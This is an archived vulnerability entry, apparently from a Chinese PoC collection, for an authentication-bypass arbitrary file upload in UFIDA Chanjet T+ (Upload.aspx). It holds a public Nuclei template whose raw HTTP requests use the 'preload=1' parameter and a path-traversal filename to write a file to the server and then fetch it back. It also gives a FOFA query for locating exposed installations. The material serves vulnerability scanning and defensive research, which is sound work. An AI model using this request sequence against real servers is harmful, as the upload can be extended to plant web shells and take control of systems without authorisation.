---
title: 'chanjet-tplus-fileupload: UFIDA Chanjet TPluse Upload.aspx - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: UFIDA Chanjet TPluse
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-tplus-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/W_OhHh3V-uiMQBVqhAlWe8HApQNvNOJOkyA2rT8Kh35iIka7JLFyfc2cO59w-P4sgpqY-p30EKOMox51rkqSmWxKUecUXbkGvx-xcF2_hHJ6Ray8xoXmaKA_9A
references:
- https://whoopscs.com/posts/cnvd-2022-60632/
- https://www.cnblogs.com/pursue-security/p/17684758.html
- https://stack.chaitin.com/vuldb/detail/157cc620-700c-47f7-9aa8-c3590a6cca04
- https://zhuanlan.zhihu.com/p/622179945
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/121573780
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# chanjet-tplus-fileupload: UFIDA Chanjet TPluse Upload.aspx - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/W_OhHh3V-uiMQBVqhAlWe8HApQNvNOJOkyA2rT8Kh35iIka7JLFyfc2cO59w-P4sgpqY-p30EKOMox51rkqSmWxKUecUXbkGvx-xcF2_hHJ6Ray8xoXmaKA_9A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UFIDA Chanjet TPluse
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file upload vulnerability in the Upload.aspx interface of UFIDA Chanjet TPlus. An attacker can use the preload parameter to bypass authentication to upload files and control the server.

## PoC

```yaml
id: chanjet-tplus-fileupload

info:
  name: UFIDA Chanjet TPluse Upload.aspx - Arbitrary File Upload
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary file upload vulnerability in the Upload.aspx interface of UFIDA Chanjet TPlus. An attacker can use the preload parameter to bypass authentication to upload files and control the server.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT%2B%20Upload.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="畅捷通-TPlus"
  tags: yonyou,chanjet,upload,intrusive,vuln

http:
  - raw:
      - |
        POST /tplus/SM/SetupAccount/Upload.aspx?preload=1 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryuirnbcvo
        Accept-Encoding: gzip

        ------WebKitFormBoundaryuirnbcvo
        Content-Disposition: form-data; name="File1"; filename="../../../img/login/{{randstr_1}}.jpg"
        Content-Type: image/jpeg

        {{randstr_2}}
        ------WebKitFormBoundaryuirnbcvo--
      - |
        GET /tplus/img/login/{{randstr_1}}.jpg HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code_1==200 && status_code_2==200"
          - "contains(body_2, '{{randstr_2}}')"
        condition: and
# digest: 4b0a00483046022100965465f04fba1599f7b04e81d63cc4b3d36a9e13d38d1e644522a9e93141e32a022100ed7f3c313cd8197fad40e9a3c296349a8a4bcd02359716c953f20dba82010209:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chanjet-tplus-fileupload-ufida-chanjet-tpluse-upload-aspx-arbitrary-file-upload.yaml`](../../pocs/2025/2025_chanjet-tplus-fileupload-ufida-chanjet-tpluse-upload-aspx-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-tplus-fileupload.yaml
- https://whoopscs.com/posts/cnvd-2022-60632/
- https://www.cnblogs.com/pursue-security/p/17684758.html
- https://stack.chaitin.com/vuldb/detail/157cc620-700c-47f7-9aa8-c3590a6cca04
- https://zhuanlan.zhihu.com/p/622179945
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/121573780
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
